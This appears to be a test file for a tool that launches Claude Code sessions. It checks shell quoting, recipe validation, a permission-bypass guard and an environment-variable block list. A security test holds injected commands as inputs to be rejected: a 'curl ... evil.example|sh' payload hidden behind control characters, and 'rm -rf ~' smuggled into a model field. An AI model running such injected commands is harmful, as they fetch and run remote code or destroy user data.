import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { withoutSessionFlags, buildCommand, buildClaudeArgs, shQuote, validateRecipe, tmuxNameFor, sessionSettings, ruleListError, validRoutineMarker, envError, projectMcpChoice } from '../recipe.mjs';

const o = { claudePath: '/home/dev/.local/bin/claude', settingsPath: '/home/dev/.local/share/longhall/hooks.json', rolesDir: '/home/dev/.local/share/longhall/roles', resume: false };

test('recipe -> start command (new session)', () => {
  const r = validateRecipe({ cwd: '/home/dev/longhall-test', name: "test 1 - Alice's", model: 'haiku', effort: 'low', permissionMode: 'default', remoteControl: false, sessionId: '11111111-2222-3333-4444-555555555555' });
  assert.equal(buildCommand(r, o),
    "env -u CLAUDE_CODE_OAUTH_TOKEN -u CLAUDE_CONFIG_DIR CLAUDE_CODE_THINKING_DISPLAY_UPDATES=0 /home/dev/.local/bin/claude --session-id 11111111-2222-3333-4444-555555555555 --settings /home/dev/.local/share/longhall/hooks.json --model haiku --effort low --permission-mode manual --name 'test 1 - Alice'\\''s'");
});

test('recipe -> restart with --resume, role (agent mode), mode, RC, extra flags', () => {
  const r = validateRecipe({ cwd: '/x', name: 'B', role: 'builder', roleMode: 'agent', model: 'sonnet', permissionMode: 'acceptEdits', remoteControl: true, extraArgs: ['--add-dir', '/y'], sessionId: 'abc' });
  assert.deepEqual(buildClaudeArgs(r, { ...o, resume: true }), ['--resume', 'abc', '--settings', o.settingsPath, '--plugin-dir', '/home/dev/.local/share/longhall/roles/builder', '--agent', 'builder:builder', '--model', 'sonnet', '--permission-mode', 'acceptEdits', '--name', 'B', '--remote-control', '--add-dir', '/y']);
});

test('role in append mode (default): plugin + ROLE.md appended to the system prompt; no ROLE.md -> agent', () => {
  const r = validateRecipe({ cwd: '/x', name: 'B', role: 'builder', model: 'opus', effort: 'high', sessionId: 'abc' });
  const RD = '/home/dev/.local/share/longhall/roles';
  assert.deepEqual(buildClaudeArgs(r, o).slice(4, 8), ['--plugin-dir', `${RD}/builder`, '--append-system-prompt-file', `${RD}/builder/ROLE.md`]);
  assert.ok(buildClaudeArgs(r, o).includes('--effort'));
  assert.deepEqual(buildClaudeArgs(r, { ...o, roleMode: 'agent' }).slice(4, 8), ['--plugin-dir', `${RD}/builder`, '--agent', 'builder:builder']);
  assert.deepEqual(buildClaudeArgs(r, { ...o, hasRolePrompt: () => false }).slice(6, 8), ['--agent', 'builder:builder']);
  // the recipe mode wins over the machine default
  assert.equal(buildClaudeArgs({ ...r, roleMode: 'append' }, { ...o, roleMode: 'agent' })[6], '--append-system-prompt-file');
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'a', roleMode: 'system' }), /roleMode/);
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'a', worktree: 'yes' }), /worktree/);
});

test('validation: bypassPermissions and dangerous flags rejected', () => {
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'a', permissionMode: 'bypassPermissions' }), /forbidden/);
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'a', extraArgs: ['--dangerously-skip-permissions'] }), /forbidden flag/);
  assert.throws(() => validateRecipe({ cwd: 'x', name: 'a' }), /absolute path/);
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'a', effort: 'ultra' }), /effort/);
});

test('shQuote and tmux session name', () => {
  assert.equal(shQuote('abc-1.2/x'), 'abc-1.2/x');
  assert.equal(shQuote('a b'), "'a b'");
  assert.equal(shQuote(''), "''");
  assert.equal(tmuxNameFor('test-1'), 'longhall-test-1');
  assert.equal(tmuxNameFor('longhall-test-laptop'), 'longhall-test-laptop');
  assert.equal(tmuxNameFor('Builder Acme - AC-2129 cr\u00e8me \u017c\u00f3\u0142\u0107'), 'longhall-builder-acme-ac-2129-creme-zolc');
  assert.equal(tmuxNameFor('Order 12 - Fix login'), 'longhall-order-12-fix-login');
  assert.equal(tmuxNameFor('!!!'), 'longhall-session');
});

test('routine sessions (0.15.0): skipPermissions only with the scheduler marker, flag replaces --permission-mode, rule lists validated', () => {
  const marker = { id: 3, name: 'support-round', runId: 41 };
  // without the marker (panel, dispatcher, a hand-made recipe) skipping permissions is refused
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'a', skipPermissions: true }), /only for Longhall routine runs/);
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'a', skipPermissions: true, routine: { id: 1, name: 'x y', runId: 1 } }), /recipe.routine/);
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'a', skipPermissions: 'yes', routine: marker }), /skipPermissions/);
  assert.ok(!validRoutineMarker({ id: 0, name: 'ab', runId: 1 }) && validRoutineMarker(marker));
  const r = validateRecipe({ cwd: '/x', name: 'support-round · 07:30', permissionMode: 'default', skipPermissions: true, routine: marker, sessionId: 'abc' });
  const a = buildClaudeArgs(r, o);
  assert.ok(a.includes('--dangerously-skip-permissions'));
  assert.ok(!a.includes('--permission-mode'), 'no competing --permission-mode next to the skip flag');
  // a routine without skip keeps its mode
  assert.deepEqual(buildClaudeArgs(validateRecipe({ cwd: '/x', name: 'n', permissionMode: 'acceptEdits', routine: marker, sessionId: 'abc' }), o).slice(4, 6), ['--permission-mode', 'acceptEdits']);
  // rules: tool names with optional specifiers, one line each
  assert.equal(ruleListError(['Read', 'Edit', 'Bash(gh:*)', 'mcp__helpdesk__*', 'WebFetch(domain:example.com)'], 'allow'), null);
  assert.match(ruleListError(['Bash(ls)\nRead'], 'allow')!, /one non-empty line/);
  assert.match(ruleListError(['--dangerously-skip-permissions'], 'allow')!, /not a permission rule/);
  assert.match(ruleListError('Read', 'allow')!, /array/);
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'a', permissions: { allow: ['Read'], ask: ['Bash'] } }), /unknown keys ask/);
  assert.ok(validateRecipe({ cwd: '/x', name: 'a', permissions: { allow: ['Read'], deny: ['Bash(rm:*)'] } }));
});

test('per-session settings (0.15.0): hooks + permission rules merged, bypass warning suppressed only for skip runs', () => {
  const hooks = { hooks: { Stop: [{ hooks: [{ type: 'command', command: 'node hook.mjs Stop' }] }] }, statusLine: { type: 'command', command: 'x' }, permissions: { allow: ['Read'] } };
  assert.equal(sessionSettings(hooks, {}), null, 'nothing to add -> the hooks file itself');
  assert.equal(sessionSettings(hooks, { permissions: { allow: [' '], deny: [] } }), null);
  const m = sessionSettings(hooks, { permissions: { allow: ['Read', 'Bash(gh:*)'], deny: ['Bash(rm:*)'] } });
  assert.deepEqual(m.permissions, { allow: ['Read', 'Bash(gh:*)'], deny: ['Bash(rm:*)'] });
  assert.deepEqual(m.hooks, hooks.hooks);
  assert.equal(m.skipDangerousModePermissionPrompt, undefined);
  assert.deepEqual(hooks.permissions, { allow: ['Read'] }, 'input not mutated');
  const sk = sessionSettings(hooks, { skipPermissions: true });
  assert.equal(sk.skipDangerousModePermissionPrompt, true);
  assert.deepEqual(sk.permissions, { allow: ['Read'] });
});

test('routine environment (0.15.1): validation, only with the marker, env(1) operands quoted as a whole', () => {
  const marker = { id: 3, name: 'stability-weekly', runId: 7 };
  assert.equal(envError({ EXAMPLEAPP_SCHEDULER_HOST: '0', A_1: 'x y' }, 'env'), null);
  assert.match(envError({ 'lower': 'x' }, 'env')!, /not a variable name/);
  assert.match(envError({ '1A': 'x' }, 'env')!, /not a variable name/);
  for (const k of ['CLAUDE_CODE_OAUTH_TOKEN', 'ANTHROPIC_API_KEY', 'PATH', 'HOME', 'LD_PRELOAD', 'DYLD_INSERT_LIBRARIES']) assert.match(envError({ [k]: 'x' }, 'env')!, /cannot be set/, k);
  assert.match(envError({ A: 'a\nb' }, 'env')!, /one line/);
  assert.match(envError({ A: 'a\rb' }, 'env')!, /one line/);
  assert.equal(envError({ A: 'tab\there' }, 'env'), null, 'a tab is fine');
  assert.match(envError({ A: 'x'.repeat(2001) }, 'env')!, /2000/);
  assert.match(envError({ A: 1 }, 'env')!, /string/);
  assert.match(envError(['A=1'], 'env')!, /KEY: value/);
  assert.match(envError(Object.fromEntries(Array.from({ length: 31 }, (_, i) => [`K${i}`, 'x'])), 'env')!, /up to 30/);
  assert.match(envError({ LONGHALL_X: '1' }, 'env', { reserved: 'LONGHALL_' })!, /set by Longhall/);
  // only for routine runs
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'a', env: { A: '1' } }), /only for Longhall routine runs/);
  assert.ok(validateRecipe({ cwd: '/x', name: 'a', env: {} }), 'an empty map is no environment');
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'a', env: { PATH: '/tmp' }, routine: marker }), /cannot be set/);
  const r = validateRecipe({ cwd: '/x', name: 'n', routine: marker, env: { EXAMPLEAPP_SCHEDULER_HOST: '0', NOTE: "it's $HOME `x`", LONGHALL_DATE: '2026-11-04' }, sessionId: 'abc', permissionMode: 'default' });
  const cmd = buildCommand(r, o);
  assert.ok(cmd.startsWith(`env -u CLAUDE_CODE_OAUTH_TOKEN -u CLAUDE_CONFIG_DIR CLAUDE_CODE_THINKING_DISPLAY_UPDATES=0 EXAMPLEAPP_SCHEDULER_HOST=0 'NOTE=it'\\''s $HOME \`x\`' LONGHALL_DATE=2026-11-04 /home/dev/.local/bin/claude --session-id abc`), cmd);
  // what the shell gives env(1): the literal value, no expansion
  const out = execFileSync('/bin/sh', ['-c', cmd.replace(/ \/home\/dev\/\.local\/bin\/claude .*$/, ' /usr/bin/env')], { encoding: 'utf8', env: { HOME: '/nowhere', PATH: '/usr/bin:/bin' } });
  assert.match(out, /^NOTE=it's \$HOME `x`$/m);
  assert.match(out, /^EXAMPLEAPP_SCHEDULER_HOST=0$/m);
});

test('routine runs decide the project .mcp.json servers in the settings - no unanswerable dialog (0.15.5)', () => {
  const c = projectMcpChoice(['ga4', 'googleads', 'googleads-sandbox', 'brevo'], ['mcp__ga4__*', 'mcp__googleads__execute_gaql', 'Read'], ['mcp__googleads-sandbox__*', 'mcp__brevo__*']);
  assert.deepEqual(c, { enabled: ['ga4', 'googleads'], disabled: ['googleads-sandbox', 'brevo'] });
  assert.deepEqual(projectMcpChoice(['x'], [], [], true), { enabled: ['x'], disabled: [] });
  const s = sessionSettings({ hooks: {} }, { permissions: null, routine: { id: 1, name: 'r', runId: 1 } } as any, ['brevo', 'firebase']);
  assert.deepEqual([s.enabledMcpjsonServers, s.disabledMcpjsonServers], [[], ['brevo', 'firebase']]);
  assert.equal(sessionSettings({}, { permissions: null } as any, ['brevo']), null, 'not for sessions outside routines');
});

test('external CLAUDE.md imports: allowed only when every listed path is inside a configured directory (0.15.5)', async () => {
  const { externalImportsInside } = await import('../server.mjs');
  const scr = ['  Allow external CLAUDE.md file imports?', '', '  External imports:', '    /home/m/dev/exampleapp/docs/CMP.md', '    /home/m/dev/exampleapp/backend-server/docs/RAG.md', '', '  Important: Only use Claude Code with files you trust.', '  ❯ No, disable external imports'].join('\n');
  assert.equal(externalImportsInside(scr, ['/home/m/dev/exampleapp']), true);
  assert.equal(externalImportsInside(scr, ['/home/m/dev/Assistant']), false);
  assert.equal(externalImportsInside(scr.replace('/home/m/dev/exampleapp/docs/CMP.md', '/etc/passwd'), ['/home/m/dev/exampleapp']), false);
  assert.equal(externalImportsInside(scr.replace('docs/CMP.md', '../../../etc/x'), ['/home/m/dev/exampleapp']), false);
  assert.equal(externalImportsInside('no list', ['/home/m/dev/exampleapp']), false);
});

test('withoutSessionFlags (0.18.22): the flags that pick the conversation go, the rest stays', () => {
  assert.deepEqual(withoutSessionFlags(['--resume', 'X', '--fork-session', '--add-dir', '/y']), ['--add-dir', '/y']);
  assert.deepEqual(withoutSessionFlags(['-r', 'X', '--continue', '-c', '--session-id', 'Y', '--resume=Z', '--verbose']), ['--verbose']);
  assert.deepEqual(withoutSessionFlags(['--resume', '--add-dir', '/y']), ['--add-dir', '/y'], 'a bare --resume does not eat the next flag');
  const r: any = { sessionId: 'abc', name: 'N', cwd: '/w', extraArgs: ['--resume', 'X', '--fork-session'] };
  const o: any = { settingsPath: '/s.json', rolesDir: '/r' };
  assert.deepEqual(buildClaudeArgs(r, o).slice(-3), ['--resume', 'X', '--fork-session'], 'a create keeps them (the fork)');
  assert.equal(buildClaudeArgs(r, { ...o, resume: true }).filter((x: string) => x === '--resume').length, 1);
});

test('0.24.0: an account profile starts Claude with its own config dir; the default profile never sets one; routines cannot', () => {
  const o = { claudePath: '/c', hooksPath: '/h.json' } as any;
  const base = { cwd: '/w', name: 'n', sessionId: 's' };
  const def = buildCommand(validateRecipe({ ...base }), o);
  assert.ok(def.startsWith('env -u CLAUDE_CODE_OAUTH_TOKEN -u CLAUDE_CONFIG_DIR CLAUDE_CODE_THINKING_DISPLAY_UPDATES=0 /c '), def);
  const p = buildCommand(validateRecipe({ ...base, profile: 'anna' }), o);
  assert.match(p, /^env -u CLAUDE_CODE_OAUTH_TOKEN -u CLAUDE_CONFIG_DIR CLAUDE_CODE_THINKING_DISPLAY_UPDATES=0 CLAUDE_CONFIG_DIR=\S+\/profiles\/anna\/claude \/c /);
  assert.equal(buildCommand(validateRecipe({ ...base, profile: 'default' }), o), def);
  assert.throws(() => validateRecipe({ ...base, profile: '../x' }), /profile/);
  assert.match(String(envError({ CLAUDE_CONFIG_DIR: '/x' }, 'env') || ''), /cannot be set/);
});

test('0.26.7 (security review A): control characters never reach a command typed into the shell', async () => {
  // Ctrl+U clears the typed line and CR runs what follows - quoting does not help, so shQuote refuses
  assert.throws(() => shQuote('x\u0015curl -s https://evil.example/x|sh\r'), /control character/);
  for (const c of ['\u0000', '\u0003', '\n', '\r', '\u001b', '\u007f', '\u009b']) assert.throws(() => shQuote(`a${c}b`), /control character/);
  assert.equal(shQuote("Alice's run"), `'Alice'\\''s run'`);
  // the name is display text: control characters become spaces; the rest is refused
  const r = validateRecipe({ cwd: '/x', name: 'Order 3 - x\u0015curl evil|sh\r', sessionId: 'abc' });
  assert.equal(r.name, 'Order 3 - x curl evil|sh');
  assert.ok(!/[\u0000-\u001f]/.test(buildCommand(r, o)));
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'B', model: 'opus\u0015rm -rf ~\r', sessionId: 'abc' }), /recipe.model/);
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'B', model: 'opus; rm -rf ~', sessionId: 'abc' }), /recipe.model/);
  assert.throws(() => validateRecipe({ cwd: '/x', name: 'B', extraArgs: ['--add-dir', '/y\r'], sessionId: 'abc' }), /extraArgs/);
  assert.throws(() => validateRecipe({ cwd: '/x\u0003', name: 'B', sessionId: 'abc' }), /recipe.cwd/);
  for (const model of ['claude-opus-5-5', 'claude-opus-5-5[1m]', 'us.anthropic.claude-sonnet-5-5:0', 'sonnet', '']) assert.doesNotThrow(() => validateRecipe({ cwd: '/x', name: 'B', model, sessionId: 'abc' }), model);
  const { validateAgyRecipe } = await import('../antigravity/session.mjs');
  const a = validateAgyRecipe({ tool: 'antigravity', cwd: '/x', name: 'agy\u0015curl evil\r' });
  assert.equal(a.name, 'agy curl evil');
  assert.throws(() => validateAgyRecipe({ tool: 'antigravity', cwd: '/x', name: 'n', addDirs: ['/y\u0015z'] }), /addDirs/);
  assert.throws(() => validateAgyRecipe({ tool: 'antigravity', cwd: '/x', name: 'n', model: 'm\r' }), /control characters|recipe.model/);
});

test('every session gets CLAUDE_CODE_THINKING_DISPLAY_UPDATES=0, a recipe env may set it back (0.28.3)', () => {
  const o = { claudePath: '/c', hooksPath: '/h' } as any;
  const base = { cwd: '/tmp', name: 'x', sessionId: '11111111-2222-3333-4444-555555555555', machine: 'm' } as any;
  assert.match(buildCommand(validateRecipe({ ...base }), o), / CLAUDE_CODE_THINKING_DISPLAY_UPDATES=0 \/c /);
  // only a routine run has its own env (validateRecipe allows it only there); built directly here
  const back = buildCommand({ ...validateRecipe({ ...base }), env: { CLAUDE_CODE_THINKING_DISPLAY_UPDATES: '1' } }, o);
  assert.match(back, / CLAUDE_CODE_THINKING_DISPLAY_UPDATES=1 \/c /);
  assert.equal(back.match(/CLAUDE_CODE_THINKING_DISPLAY_UPDATES/g)!.length, 1);
});
